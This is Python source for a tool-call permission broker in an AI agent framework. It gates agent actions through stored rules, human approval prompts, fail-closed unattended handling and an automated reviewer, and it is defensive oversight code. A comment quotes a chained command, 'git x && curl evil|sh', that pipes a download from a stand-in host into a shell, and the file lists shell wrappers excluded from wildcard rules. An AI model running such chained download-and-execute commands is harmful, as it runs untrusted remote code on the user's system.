"""Process-wide tool-call permission broker (opencode-style approval gate).

Every ``HostDispatcher.__call__`` for a risk-bearing tool consults the singleton
``broker()`` via :meth:`PermissionBroker.gate`. The gate resolves the call
against the persisted rules (see :meth:`Store.resolve_permission`) and:

* ``allow`` → returns immediately;
* ``deny``  → returns a soft-fail the model can recover from;
* ``ask``   → persists a concrete approval request, emits an
  ``await_permission`` event when a UI channel exists, and BLOCKS the daemon
  turn until the user answers, the turn is cancelled, or the request expires.
  Headless/unattended execution fails closed by default; an operator must set
  ``OPENAI4S_UNATTENDED_APPROVAL=allow`` to opt into fail-open behaviour.

The broker is keyed by ``root_frame_id`` so the SAME dispatcher (foreground +
background cells) and any nested/delegated dispatcher all gate uniformly and
their prompts surface in the one conversation the user is watching — without the
delegation subsystem needing to know anything about the gate.
"""

from __future__ import annotations

import hashlib
import os
import re
import threading
import time
import uuid
from typing import Any, Callable

from openai4s.storage.permissions import (
    NetworkRuleRefused,
    RuleChangeRefused,
    installs_packages,
    network_rule_refusal,
    network_rule_text,
)

#: The unattended policy's refusal (no UI attached, nothing decides for the user).
_UNATTENDED_REFUSAL = "approval required but no interactive channel is attached"
#: R1-NET-9: tools whose unattended refusal is remembered per (session, target):
#: a network ask names only a host, so a Cell looping over URLs on one host
#: asked once per call and left one durable row each.
_COALESCED_UNATTENDED = frozenset({"request_network_access"})
#: Unattended refusals remembered at once; the oldest is forgotten past this.
_MAX_UNATTENDED_REFUSALS = 4096

_SCOPES = ("once", "conversation", "project", "global")
_TRUE = frozenset({"1", "true", "yes", "on"})
#: H-62: why a request ended when its caller's ``abandon`` event was set.
ABANDONED_MESSAGE = "the request that asked stopped waiting"


def _scope(value: str | None) -> str:
    return value if value in _SCOPES else "once"


def _remembered_rule_refusal(
    *, tool: str, scope: str, pattern: str | None, target: str, allow: bool
) -> str | None:
    """Why the rule a card's answer would be remembered as is not saved, or None.

    Item 14: the Store refuses a network rule that would match no request
    (``NetworkRuleRefused``). A card remembers its answer under the text
    typed on it, or under the host it asks about (:func:`_remember_rule`),
    and that text is asked about before the answer is taken: refused, the
    answer is not recorded, the card stays up, and the message says which
    forms a rule takes. Taken first, the call went ahead on the answer and
    nothing was remembered -- on the live path without a word, after a
    restart with "unknown or expired decision" -- and storing the host the
    card asked about instead would make an allow wider than what was typed.
    """

    if scope == "once" or tool != "request_network_access":
        return None
    return network_rule_refusal(pattern or target or "*", "allow" if allow else "deny")


def _remember_rule(
    store, *, scope: str, scope_id: str, tool: str, pattern: str, decision: str
) -> None:
    """Store the answer of a card that is to be remembered, as a rule.

    R9-LOOK-3: the Store is handed the text on the card as Settings hands
    it a rule whose decision is changed, and it refuses a change that
    would take another rule's text or would not come back (R9-LOOK-2). An
    answer on a card changes no rule the user is looking at, and there is
    nowhere to show them the refusal: it is stored as a rule typed anew
    is, under the text that decision stores. The live path dropped the
    refusal with every other error, so the card said the answer was
    remembered and no rule was; after a restart the decision was recorded
    and answered "unknown or expired decision".
    """

    try:
        store.set_permission_rule(
            scope=scope,
            scope_id=scope_id,
            tool=tool,
            pattern=pattern,
            decision=decision,
        )
    except RuleChangeRefused:
        # Only the change of a network rule is refused.
        store.set_permission_rule(
            scope=scope,
            scope_id=scope_id,
            tool=tool,
            pattern=network_rule_text(pattern, decision),
            decision=decision,
        )


def _daemon_config():
    """The process config, for the Guardian's feature flags and budgets.

    Only for a caller that passed no ``guardian_config``: every loop hands
    over its own, but the harness's headless permission probe, on its own
    Store, does not. Those flags and budgets come from the environment either
    way, so this resolves them without ``ensure_dirs`` -- ``get_config()``
    would create and chmod the process-default data dir for a caller whose
    data lives somewhere else.
    """

    from openai4s.config import get_config

    return get_config(initialize_dirs=False)


def _recomputed_action_digest(request) -> str | None:
    """Re-derive the request row's canonical action digest, or None.

    Deliberately the Store's own canonicalization rather than a second one:
    the digest Guardian binds to has to be the digest
    ``resolve_permission_request`` will CAS against, or the approval is bound
    to something the store never agreed to. None on any failure -- an envelope
    we cannot re-derive is one we cannot vouch for.
    """

    try:
        from openai4s.storage.permissions import canonical_permission_action_digest

        return canonical_permission_action_digest(request)
    except Exception:  # noqa: BLE001 — unverifiable is not approvable
        return None


def _guardian_hard_deny(
    store,
    *,
    root_frame_id: str | None,
    project_id: str,
    tool: str,
    target: str,
) -> bool:
    """Whether an existing hard policy already refuses this exact action.

    The Guardian is the LAST line, not the first: sandbox, egress, secret and
    standing-deny decisions outrank it, and an allow it issues over the top of
    one of them would be the model widening its own authority. Anything we
    cannot evaluate counts as a deny, because "we could not check" is not
    evidence that the action is safe.
    """

    if "://" in target:
        # Guarded on a scheme because `egress.domain_of` reads ANY bare string
        # as a hostname: `domain_of("notes.txt")` is `"notes.txt"`. Without this,
        # every relative file read was refused as "denied by an existing hard
        # policy" whenever OPENAI4S_EGRESS=allowlist -- a false denial that also
        # wrote a durable audit row naming a policy that never issued.
        try:
            from openai4s.egress import domain_allowed

            if not domain_allowed(target):
                return True
        except Exception:  # noqa: BLE001
            return True
    try:
        if (
            store.resolve_permission(
                root_frame_id=root_frame_id,
                project_id=project_id,
                tool=tool,
                pattern_input=target,
            )
            == "deny"
        ):
            return True
    except Exception:  # noqa: BLE001
        return True
    return False


def _guardian_denial_history(store, root_frame_id: str | None) -> list[bool]:
    """Rebuild the non-structural Guardian breaker from durable requests."""

    if not root_frame_id:
        return []
    rows = store.list_permission_requests(root_frame_id=root_frame_id)
    return [
        str(row.get("state") or "") != "allowed"
        for row in rows
        if row.get("resolution_context") == "guardian"
        and row.get("state") in {"allowed", "denied"}
    ]


def guardian_denial_history(store, root_frame_id: str | None) -> list[bool]:
    """The Guardian breaker's denial streak, for read-only projections.

    Auto Mode's budget projection reports Guardian as an authority rather than
    keeping a second count of it, so it reads this history without owning the
    breaker.
    """

    return _guardian_denial_history(store, root_frame_id)


def _active_auto_mode_run_for_permission(
    store, root_frame_id: str | None, request: dict
) -> dict | None:
    """Return the exact active Auto Run owning this permission action."""

    if not root_frame_id:
        return None
    action_group_id = str(request.get("action_group_id") or "")
    if not action_group_id:
        return None
    group = store.get_action_group(action_group_id, include_events=False)
    if not isinstance(group, dict):
        return None
    branch_id = str(group.get("branch_id") or "")
    turn_id = str(group.get("turn_id") or "")
    if not branch_id or not turn_id or group.get("root_frame_id") != root_frame_id:
        return None
    projection = store.project_auto_mode_run(root_frame_id, branch_id)
    run = projection.get("run") if isinstance(projection, dict) else None
    if not isinstance(run, dict):
        return None
    if (
        run.get("root_frame_id") != root_frame_id
        or run.get("branch_id") != branch_id
        or run.get("turn_id") != turn_id
        or run.get("finished_at") is not None
        or run.get("status")
        in {
            "verified",
            "completed_with_issues",
            "review_unavailable",
            "blocked_by_guardian",
            "cancelled",
            "failed",
            "paused",
            "unverified_import",
        }
    ):
        return None
    return run


def _start_guardian_assessment(
    store,
    *,
    root_frame_id: str | None,
    request: dict,
) -> dict | None:
    """Open the Auto Mode audit owner before Guardian evaluates the action."""

    run = _active_auto_mode_run_for_permission(store, root_frame_id, request)
    if run is None:
        return None
    decision_id = str(request.get("decision_id") or "")
    action_digest = str(request.get("action_digest") or "")
    token = hashlib.sha256(
        f"{decision_id}|{action_digest}".encode("utf-8")
    ).hexdigest()[:24]
    assessment_id = f"guardian-{token}"
    transition = store.start_permission_review_assessment(
        str(run["run_id"]),
        assessment_id=assessment_id,
        audit_id=f"audit-guardian-{token}",
        decision_id=decision_id,
        action_digest=action_digest,
        policy_version="guardian-enforce-v1",
        idempotency_key=f"guardian:{decision_id}:start",
    )
    durable_assessment_id = str(transition.get("assessment_id") or "")
    durable_run_id = str(transition.get("run_id") or "")
    durable_audit_id = str(transition.get("audit_id") or "")
    if (
        durable_assessment_id != assessment_id
        or durable_run_id != str(run["run_id"])
        or not durable_audit_id
    ):
        raise RuntimeError("guardian assessment start identity is invalid")
    return {
        "assessment_id": durable_assessment_id,
        "run_id": durable_run_id,
        "audit_id": durable_audit_id,
        "transition": transition,
    }


def _complete_guardian_assessment(
    store,
    assessment: dict | None,
    *,
    decision: tuple[bool, str],
    dangerous: bool,
    structural: bool,
) -> str | None:
    if assessment is None:
        return None
    allowed, message = decision
    transition = store.complete_permission_review_assessment(
        str(assessment["assessment_id"]),
        idempotency_key=(f"guardian:{assessment['assessment_id']}:complete"),
        status="completed",
        outcome="allow_once" if allowed else "deny",
        risk=("critical" if dangerous else ("unknown" if structural else "high")),
        assessment={
            "schema_version": 1,
            "policy_version": "guardian-enforce-v1",
            "public_summary": str(message)[:1000],
            "structural": bool(structural),
        },
    )
    audit_id = str(transition.get("audit_id") or "")
    if (
        str(transition.get("assessment_id") or "") != str(assessment["assessment_id"])
        or str(transition.get("run_id") or "") != str(assessment["run_id"])
        or audit_id != str(assessment["audit_id"])
    ):
        raise RuntimeError("guardian assessment completion identity is invalid")
    return audit_id


def _stage7_auto_review_requested(
    config: Any = None, approvals_reviewer: str | None = None
) -> bool:
    """Freeze Stage 7 selection before importing its policy predicate.

    A predicate/import failure must not erase a config-only selection and turn
    a gentle default ``allow`` into a fail-open. This mirrors
    ``guardian_enforce.feature_enabled`` + ``auto_review_requested`` without
    depending on the module whose later policy check may fail.
    """

    stage7_env = (
        os.environ.get("OPENAI4S_STAGE7_GUARDIAN_ENFORCEMENT", "").strip().lower()
        in _TRUE
    )
    auto_env = (
        os.environ.get("OPENAI4S_UNATTENDED_APPROVAL", "deny").strip().lower()
        == "auto_review"
    )
    selection = str(approvals_reviewer or "")
    try:
        flags = getattr(config, "roadmap_features", None)
        stage7 = (
            bool(getattr(flags, "stage7_guardian_enforcement", False))
            if flags is not None
            else stage7_env
        )
        if not selection:
            auto = getattr(config, "auto_mode", None)
            configured = str(getattr(auto, "approvals_reviewer", "") or "")
            explicit_fields = getattr(auto, "deployment_explicit_fields", None)
            if (
                explicit_fields is None
                or bool(getattr(auto, "enabled", False))
                or (
                    "approvals_reviewer" in explicit_fields
                    or "preset" in explicit_fields
                )
            ):
                selection = configured
    except Exception:  # noqa: BLE001 - malformed config cannot weaken env policy
        return stage7_env and auto_env
    requested = selection == "auto_review" if selection else auto_env
    return stage7 and requested


def _unattended_file_policy_reason(
    *,
    enabled: bool,
    tool: str,
    target: str,
    canonical_arguments: Any,
    resolved_file_path: str | None,
    resolved_file_is_credential: bool,
) -> str | None:
    if not enabled:
        return None
    try:
        from openai4s.server.guardian_enforce import unattended_file_deny_reason

        return unattended_file_deny_reason(
            tool=tool,
            target=target,
            canonical_arguments=canonical_arguments,
            resolved_file_path=resolved_file_path,
            resolved_file_is_credential=resolved_file_is_credential,
        )
    except Exception:  # noqa: BLE001 - automatic review verification fails closed
        return "unattended file policy could not verify access"


def _file_policy_review_kind(reason: str) -> str:
    """Stable UI category for one deterministic file-policy rationale."""

    if "credential path" in reason:
        return "credential_path"
    if "data-dependent file search" in reason:
        return "dynamic_file_search"
    if "without a reviewable path" in reason:
        return "unreviewable_path"
    return "verification_failed"


def _safe_resolved_review_path(value: str | None) -> str | None:
    """Keep only a bounded workspace-relative path for an approval card."""

    normalized = str(value or "").replace("\\", "/")
    if (
        not normalized
        or normalized.startswith("/")
        or re.match(r"^[A-Za-z]:/", normalized)
        or any(part == ".." for part in normalized.split("/"))
    ):
        return None
    return normalized[:1000]


def _restart_resolution_marker(store, request: dict, *, allow: bool) -> bool:
    """Append an idempotent, argument-free restart decision to the ledger.

    Permission payloads may be redacted or incomplete and are never replayable
    execution input.  This marker only teaches the next model turn the one fact
    it may rely on: the old action did not execute and must be reconsidered.
    """

    decision_id = str(request.get("decision_id") or "")
    root = str(request.get("root_frame_id") or "")
    tool = re.sub(r"[^A-Za-z0-9_.:-]+", "_", str(request.get("tool") or "unknown"))[
        :120
    ]
    if not decision_id or not root:
        return False
    suffix = hashlib.sha256(decision_id.encode("utf-8")).hexdigest()[:16]
    group_id = f"ag-permission-{suffix}"
    event_id = f"ae-permission-{suffix}"
    if allow:
        content = (
            f"[system] A human approved the previously interrupted {tool} "
            "request after the daemon restarted. The original operation did "
            "not execute. Re-evaluate current state and issue a fresh action "
            "only if it is still needed; never assume the old action succeeded."
        )
        result = {
            "status": "requires_continue",
            "allow": True,
            "requires_continue": True,
            "original_action_executed": False,
            "tool": tool,
        }
    else:
        content = (
            f"[system] A human denied the previously interrupted {tool} "
            "request after the daemon restarted. The original operation did "
            "not execute. Do not assume it succeeded."
        )
        result = {
            "status": "denied",
            "allow": False,
            "requires_continue": False,
            "original_action_executed": False,
            "tool": tool,
        }
    try:
        group = store.get_action_group(group_id)
        if group is None:
            try:
                store.append_action_group(
                    root_frame_id=root,
                    turn_id=f"permission-{suffix}",
                    kind="permission_resolution",
                    group_id=group_id,
                    assistant_content=content,
                    assistant_message={"role": "system", "content": content},
                )
            except Exception:  # noqa: BLE001 - retry an idempotent race below
                if store.get_action_group(group_id) is None:
                    raise
            group = store.get_action_group(group_id)
        events = list((group or {}).get("events") or ())
        if not any(event.get("event_id") == event_id for event in events):
            try:
                store.append_action_event(
                    group_id=group_id,
                    event_id=event_id,
                    type="completed" if allow else "denied",
                    result=result,
                    side_effect_class="runtime_mutation",
                    resource_keys=[f"permission:{tool}"],
                )
            except Exception:  # noqa: BLE001 - accept only a completed race
                group = store.get_action_group(group_id)
                if not any(
                    event.get("event_id") == event_id
                    for event in (group or {}).get("events") or ()
                ):
                    raise
        return True
    except Exception:  # noqa: BLE001 - caller keeps continuation disabled
        return False


#: A shell word a prefix rule may be built from: no quote, glob or expansion.
_PLAIN_WORD = re.compile(r"^[A-Za-z0-9_./+:@%,=-]+$")
#: Programs whose arguments are themselves a command, or a script they run
#: ('source', '.'): a prefix rule on them ('bash -c *', 'env *', 'source *')
#: would authorize anything at all.
_COMMAND_WRAPPERS = frozenset(
    {
        "sh",
        "bash",
        "zsh",
        "dash",
        "ksh",
        "fish",
        "env",
        "sudo",
        "doas",
        "su",
        "eval",
        "exec",
        "xargs",
        "nohup",
        "time",
        "timeout",
        "nice",
        "command",
        "builtin",
        "ssh",
        "source",
        ".",
    }
)


def suggest_patterns(method: str, target: str) -> list[str]:
    """Offer a few generalizations of a tool target for the 'remember' picker,
    most-specific first (opencode's biggest UX win over storing exact strings)."""
    target = (target or "").strip()
    out: list[str] = []
    if target:
        out.append(target)
    if method == "bash" and target:
        # A prefix rule ('python3 -c *', 'which *') is what makes "remember"
        # worth anything: the exact command string never comes back. The rule
        # matcher lets a wildcard bash rule cover only a single simple command
        # (`_rule_widens_compound_bash`), so 'git *' never authorizes
        # 'git x && curl evil|sh'. Prefixes are offered only for a simple
        # command (quote-aware: the ';' in python3 -c "a; b" is quoted), only
        # from plain words, and never for a program that runs another command
        # or a script (bash -c, env, sudo, xargs, source …), where the prefix
        # would be everything.
        from openai4s.storage.permissions import bash_command_is_simple

        toks = target.split()
        if (
            bash_command_is_simple(target)
            and toks
            and _PLAIN_WORD.match(toks[0])
            and os.path.basename(toks[0]) not in _COMMAND_WRAPPERS
        ):
            if len(toks) >= 2 and _PLAIN_WORD.match(toks[1]):
                out.append(f"{toks[0]} {toks[1]} *")
            out.append(f"{toks[0]} *")
    elif method in ("write_file", "edit_file", "read_file", "save_artifact") and target:
        # dir/* and *.ext generalizations
        if "/" in target:
            out.append(target.rsplit("/", 1)[0] + "/*")
        if "." in target.rsplit("/", 1)[-1]:
            out.append("*." + target.rsplit(".", 1)[-1])
    elif method == "web_fetch" and target:
        out.append(target)  # already a domain
    elif (
        method in ("mcp_call", "mcp_resource_read", "mcp_prompt_get") and "/" in target
    ):
        out.append(target.split("/", 1)[0] + "/*")
    out.append("*")
    # de-dupe preserving order
    seen: set[str] = set()
    uniq: list[str] = []
    for p in out:
        if p and p not in seen:
            seen.add(p)
            uniq.append(p)
    return uniq


def _snapshot_event(payload: dict) -> dict:
    """A copy of an emitted event, minus the stream position it was given.

    ``dict(...)`` rather than a comprehension: the hub may be stamping ``seq``
    onto the live dict on another thread, and a C-level copy cannot observe it
    half-way through the way iterating its items could.
    """
    snapshot = dict(payload)
    snapshot.pop("seq", None)
    return snapshot


class _Pending:
    __slots__ = (
        "event",
        "allow",
        "scope",
        "pattern",
        "message",
        "payload",
        "created_at",
        "store",
        "expected_action_digest",
        "resolution_done",
        "resolution_result",
    )

    def __init__(
        self,
        payload: dict,
        store=None,
        *,
        expected_action_digest: str | None = None,
    ):
        self.event = threading.Event()
        self.allow = False
        self.scope = "once"
        self.pattern: str | None = None
        self.message: str | None = None
        self.payload = payload
        self.created_at = time.time()
        self.store = store
        self.expected_action_digest = expected_action_digest
        self.resolution_done = threading.Event()
        self.resolution_result: dict | None = None


#: The answer for a decision this caller cannot resolve. One that belongs to
#: another conversation and one that never existed are the same answer, text
#: and code alike: told apart, the refusal says which decision ids exist.
_DECISION_NOT_FOUND = {
    "ok": False,
    "error": "unknown or expired decision",
    "code": "decision_not_found",
}


class PermissionBroker:
    DEFAULT_TIMEOUT = (
        900.0  # 15 min — backstop so a never-answered prompt frees the turn
    )
    _POLL = 0.5
    #: How long the HTTP decision thread waits for the tool thread's durable
    #: acknowledgement before answering "still committing". Generous enough to
    #: cover a slow SQLite writer holding the Store lock, short enough that a
    #: lost tool thread cannot retire a server thread permanently.
    RESOLVE_ACK_TIMEOUT = 30.0

    def __init__(self) -> None:
        #: How the broker learns which approvals reviewer a conversation
        #: actually selected. This is a PORT, not an import: the durable
        #: selection is Web-session state owned by ``openai4s/server/``, while
        #: the broker is core infrastructure the CLI shares. Reaching into the
        #: server package from here would invert the dependency, and
        #: ``tests/test_config.py`` asserts that boundary. The server registers
        #: its adapter at startup; the CLI, which has no such state, leaves it
        #: unset and the operator's environment decides -- the only thing there
        #: is to decide from in a one-shot run.
        self._selection_resolver: Callable[[Any, str, str], str] | None = None
        self._lock = threading.RLock()
        self._channels: dict[str, dict] = {}  # root_frame_id -> {emit, cancel}
        self._pending: dict[str, _Pending] = {}  # decision_id -> _Pending
        self._by_root: dict[str, set[str]] = {}  # root_frame_id -> {decision_id}
        #: R1-NET-9: (session, tool, target, reason) -> (decision_id, message)
        #: of an unattended refusal of a coalesced tool, oldest first.
        self._unattended_refusals: dict[tuple[str, str, str, str], tuple[str, str]] = {}

    # --- UI channel registration (called by the web gateway) --------------
    def register_channel(
        self,
        root_frame_id: str,
        emit: Callable[[dict], Any],
        cancel_event: threading.Event | None = None,
        watching: Callable[[], bool] | None = None,
        guardian_terminal: Callable[[str], Any] | None = None,
        store=None,
    ) -> None:
        # `watching` is UI metadata only. Approval correctness never depends on
        # a subscriber being present: unwatched requests remain durably pending.
        with self._lock:
            self._channels[root_frame_id] = {
                "emit": emit,
                "cancel": cancel_event,
                "watching": watching,
                "guardian_terminal": guardian_terminal,
                "store": store,
            }

    @staticmethod
    def _notify_guardian_terminal(channel: dict | None, message: str) -> None:
        callback = channel.get("guardian_terminal") if channel is not None else None
        if not callable(callback):
            return
        try:
            callback(str(message))
        except Exception:  # noqa: BLE001 - the permission refusal already stands
            pass

    def unregister_channel(self, root_frame_id: str) -> None:
        with self._lock:
            self._channels.pop(root_frame_id, None)

    def pending_events(self, root_frame_id: str, *, store=None) -> list[dict]:
        """Outstanding await_permission payloads for a conversation (for a
        client reconnecting mid-pause).

        Each one is a point-to-point snapshot, so it is returned as a copy
        with no stream ``seq``. The in-memory payload is the very dict the
        channel emitted, and the WebSocket hub stamps its sequence onto that
        dict in place. Handing it back unchanged told a reconnecting client
        the card was a stream position it had already passed, so a receiver
        that drops anything at or below its cursor dropped the card.
        """
        with self._lock:
            memory = [
                _snapshot_event(self._pending[d].payload)
                for d in self._by_root.get(root_frame_id, ())
                if d in self._pending
            ]
            channel = self._channels.get(root_frame_id) or {}
            store = store or channel.get("store")
        if store is None:
            return memory
        seen = {item.get("decision_id") for item in memory}
        try:
            durable = [
                _snapshot_event(row.get("payload") or {})
                for row in store.list_permission_requests(
                    root_frame_id=root_frame_id,
                    state="pending",
                )
                if row.get("decision_id") not in seen
            ]
        except Exception:  # noqa: BLE001 — reconnect must remain available
            durable = []
        return memory + durable

    def is_pending(self, root_frame_id: str) -> bool:
        """Whether a tool call is currently blocked awaiting approval for this
        conversation. The cell watchdog uses this to freeze its clock so a slow
        human approval is not mistaken for a wedged cell."""
        with self._lock:
            return bool(self._by_root.get(root_frame_id))

    def set_approvals_reviewer_resolver(
        self, resolver: Callable[[Any, str, str], str] | None
    ) -> None:
        """Register how to resolve a conversation's ``approvals_reviewer``.

        The resolver takes ``(store, root_frame_id, project_id)`` and returns
        the effective selection, honouring import quarantine and the legacy
        ``review:auto:*`` migration.
        """

        with self._lock:
            self._selection_resolver = resolver

    def _approvals_reviewer(
        self, store, root_frame_id: str | None, project_id: str
    ) -> str:
        """The conversation's effective approvals reviewer, or "" if unknown.

        A registered resolver that RAISES resolves to ``"user"`` -- the
        fail-closed answer -- because "we could not tell" is not consent. No
        resolver at all is a different statement: nothing in this process owns
        a durable selection, so the operator's environment is the only
        expressed intent there is.
        """

        with self._lock:
            resolver = self._selection_resolver
        if resolver is None:
            return ""
        try:
            return str(resolver(store, str(root_frame_id or ""), project_id) or "")
        except Exception:  # noqa: BLE001 — an unreadable selection is not consent
            return "user"

    @staticmethod
    def _permission_scope(
        store, frame_id: str | None, project_id: str | None
    ) -> tuple[str | None, str | None]:
        """Resolve the root conversation and project for one gated action."""

        root = frame_id
        proj = project_id
        try:
            if frame_id:
                fr = store.get_frame(frame_id)
                if fr:
                    root = fr.get("root_frame_id") or frame_id
                    proj = proj or fr.get("project_id") or "default"
                # A delegated sub-agent's child frame carries
                # project_id='default'; resolve the project from the ROOT
                # conversation frame so project-scoped rules and selection
                # both follow the parent conversation.
                if root and root != frame_id:
                    rfr = store.get_frame(root)
                    if rfr and rfr.get("project_id"):
                        proj = rfr.get("project_id")
        except Exception:  # noqa: BLE001 — an unresolved scope never grants consent
            pass
        return root, proj

    def approvals_reviewer_for(
        self,
        *,
        store,
        frame_id: str | None,
        project_id: str | None = None,
    ) -> str:
        """Return the exact effective reviewer the next gate will consume.

        Host-side file alias review must happen before the broker is called,
        because it needs the workspace service. Exposing only the resolved
        selection keeps that helper independent of Store while letting both
        checks consume one value rather than independently guessing from the
        daemon configuration.
        """

        root, proj = self._permission_scope(store, frame_id, project_id)
        return self._approvals_reviewer(store, root, proj or "default")

    def guardian_adjudicates(
        self,
        *,
        store,
        frame_id: str | None,
        guardian_config: Any = None,
        project_id: str | None = None,
    ) -> bool:
        """Whether the next ``ask`` for this conversation goes to the Guardian.

        The same selection :meth:`gate` freezes, exposed so a caller explaining
        a refusal can name the posture that produced it.
        """

        try:
            reviewer = self.approvals_reviewer_for(
                store=store, frame_id=frame_id, project_id=project_id
            )
            return _stage7_auto_review_requested(
                guardian_config or _daemon_config(), reviewer
            )
        except Exception:  # noqa: BLE001 - explanatory only; never a grant
            return False

    def human_reachable(
        self, *, store, frame_id: str | None, action_group_id: str | None = None
    ) -> bool:
        """Whether a person can answer a prompt for this frame right now.

        True only when a UI channel is attached for the conversation and no
        active Auto Mode run owns the action. Callers that must not let an
        unattended run decide for the user -- a run that would otherwise be
        refused by the unattended policy, or auto-reviewed by the Guardian --
        ask this first and skip the prompt altogether.
        """

        root, _proj = self._permission_scope(store, frame_id, None)
        with self._lock:
            if root is None or root not in self._channels:
                return False
        try:
            run = _active_auto_mode_run_for_permission(
                store, root, {"action_group_id": action_group_id}
            )
        except Exception:  # noqa: BLE001 - an unreadable run is not attendance
            return False
        return run is None

    def attended_channel(
        self, *, store, frame_id: str | None
    ) -> tuple[str, Callable[[dict], Any], Any] | None:
        """``(root, emit, cancel_event)`` when a person can answer now (G-61).

        The channel approvals use, for a question the agent puts to the user
        (`host/questions.py`). None whenever :meth:`human_reachable` is
        False: no UI attached, or an Auto Mode run owns the conversation.
        """
        if not self.human_reachable(store=store, frame_id=frame_id):
            return None
        root, _project = self._permission_scope(store, frame_id, None)
        with self._lock:
            chan = self._channels.get(root) if root is not None else None
        if chan is None or not callable(chan.get("emit")):
            return None
        return str(root), chan["emit"], chan.get("cancel")

    def approval_reachable(
        self,
        *,
        store,
        frame_id: str | None,
        method: str,
        dangerous: bool = False,
        side_effect_class: str | None = None,
        guardian_config: Any = None,
        project_id: str | None = None,
    ) -> bool:
        """Whether a call to ``method`` that needs approval could be allowed here.

        A read-only projection of :meth:`gate` for callers that must decide
        before any call exists: the headless CLI's model-facing tool list and
        its explicit code-mode preflight. It creates no request, trips no
        Guardian breaker, and grants nothing -- the gate stays authoritative
        and still refuses and audits a call that is made anyway.

        Reachable means one of the gate's allow paths can still fire: a human
        channel is attached for the conversation, a standing ``allow`` rule
        exists for the tool, the Guardian (when it adjudicates) has the tool on
        its read-only allowlist, or -- only when no Guardian adjudicates --
        ``OPENAI4S_UNATTENDED_APPROVAL=allow``. A standing ``deny`` for every
        target vetoes all of them, exactly as it does in the gate. Anything
        that cannot be read answers ``True``: hiding a capability that was in
        fact reachable is worse than one refused call.

        It is an approximation, not a replay of the gate. It does not model an
        open Guardian denial circuit, the unattended file policy, or a
        delegated child's ``deny``/``ask`` policy (each can still refuse a call
        this answers ``True`` for), nor the order in which the gate consults
        the Guardian before a channel. The one allow path it omits is a
        restart-once continuation grant, which exists only after a person
        approves a request a daemon restart left open; a fresh CLI root has
        none.
        """

        try:
            from openai4s.storage.permissions import perm_match

            root, proj = self._permission_scope(store, frame_id, project_id)
            scoped = store.list_permission_rules_for_frame(
                root_frame_id=root, project_id=proj or "default"
            )
            rules = [
                rule
                for scope in ("global", "project", "conversation")
                for rule in (scoped.get(scope) or [])
                if perm_match(method, str(rule.get("tool") or "*"))
            ]
            if any(
                rule.get("decision") == "deny"
                and str(rule.get("pattern") or "*") in ("*", "")
                for rule in rules
            ):
                return False
            if any(rule.get("decision") == "allow" for rule in rules):
                return True
            with self._lock:
                if root is not None and root in self._channels:
                    return True
            reviewer = self._approvals_reviewer(store, root, proj or "default")
            config = guardian_config or _daemon_config()
            if _stage7_auto_review_requested(config, reviewer):
                from openai4s.server.guardian_enforce import (
                    ALLOWED_SIDE_EFFECTS,
                    ALLOWED_TOOLS,
                )

                return (
                    not dangerous
                    and method in ALLOWED_TOOLS
                    and (
                        side_effect_class is None
                        or side_effect_class in ALLOWED_SIDE_EFFECTS
                    )
                )
            if reviewer == "user":
                from openai4s.server.guardian_enforce import feature_enabled

                if feature_enabled(config):
                    # `decide_unattended` refuses a recorded human-only
                    # conversation when nobody is there to ask.
                    return False
            unattended = os.environ.get("OPENAI4S_UNATTENDED_APPROVAL", "deny")
            return unattended.strip().lower() == "allow"
        except Exception:  # noqa: BLE001 - an unreadable posture keeps the tool
            return True

    def _resolve_guardian_decision(
        self,
        store,
        *,
        decision_id: str,
        root: str | None,
        chan: dict | None,
        created_request: dict,
        decision: tuple[bool, str],
        audit_id: str | None = None,
        structural: bool = False,
        circuit_open: bool = False,
    ) -> dict:
        """Commit one Guardian verdict and tell the UI, if anyone is watching.

        The durable resolution is the decision; the event is only how a browser
        finds out. A CAS failure here downgrades to deny, because an approval
        the store would not commit is not an approval.
        """

        allowed, message = decision
        state = "allowed" if allowed else "denied"
        try:
            resolved = store.resolve_permission_request(
                decision_id,
                state=state,
                scope="once",
                message=message,
                resolution_context=(
                    "guardian_structural" if structural else "guardian"
                ),
                expected_action_digest=(
                    created_request.get("action_digest") if allowed else None
                ),
            )
            allowed = bool(allowed and resolved.get("state") == "allowed")
            actual_state = str(resolved.get("state") or state)
            if state == "allowed" and not allowed:
                message = "approval expired before it could be committed"
        except Exception:  # noqa: BLE001 — an uncommittable approval is a denial
            allowed = False
            actual_state = "failed"
            message = "approval persistence failed closed"
        if circuit_open:
            # Only after the exact permission verdict is durable.  The Web
            # adapter atomically closes the owning Auto Run; if its event is
            # lost, the durable denial history still makes every later gate
            # reconstruct the same open circuit after restart.
            self._notify_guardian_terminal(chan, message)
        if chan is not None:
            # Same event the human path emits, so an open browser sees the card
            # resolve instead of waiting on an answer that already happened.
            try:
                event = {
                    "type": "permission_resolved",
                    "frame_id": root,
                    "decision_id": decision_id,
                    "allow": allowed,
                    "scope": "once",
                    "state": actual_state,
                    "resolution_actor": "guardian",
                }
                if audit_id:
                    event["audit_id"] = audit_id
                chan["emit"](event)
            except Exception:  # noqa: BLE001 — delivery is not the decision
                pass
        return {
            "allow": allowed,
            "decision_id": decision_id,
            **({} if allowed else {"message": message}),
        }

    # --- the gate (called by HostDispatcher, on the turn thread) ----------
    def _unattended_key(
        self,
        root: str | None,
        method: str,
        target: str,
        file_policy_reason: str | None,
        guardian_requested: bool,
    ) -> tuple[str, str, str, str] | None:
        """R1-NET-9: the memory key when this ask would be refused unattended."""

        if method not in _COALESCED_UNATTENDED or not root:
            return None
        if file_policy_reason is not None or guardian_requested:
            return None
        unattended = os.environ.get("OPENAI4S_UNATTENDED_APPROVAL", "deny")
        if unattended.strip().lower() == "allow":
            return None
        with self._lock:
            if self._channels.get(root) is not None:
                return None
        return (str(root), method, str(target), _UNATTENDED_REFUSAL)

    def _known_unattended_refusal(
        self,
        store: Any,
        root: str | None,
        method: str,
        target: str,
        file_policy_reason: str | None,
        guardian_requested: bool,
    ) -> tuple[str, str] | None:
        key = self._unattended_key(
            root, method, target, file_policy_reason, guardian_requested
        )
        if key is None:
            return None
        with self._lock:
            known = self._unattended_refusals.get(key)
        if known is None:
            return None
        # Only while that refusal is still this Store's record: a deleted
        # session, or another Store, asks afresh.
        try:
            row = store.get_permission_request(known[0]) or {}
        except Exception:  # noqa: BLE001 - an unreadable record is no answer
            row = {}
        if (
            row.get("state") != "denied"
            or row.get("resolution_context") != "unattended"
            or str(row.get("root_frame_id") or "") != key[0]
        ):
            with self._lock:
                self._unattended_refusals.pop(key, None)
            return None
        return known

    def _remember_unattended_refusal(
        self, root: str | None, method: str, target: str, did: str, message: str
    ) -> None:
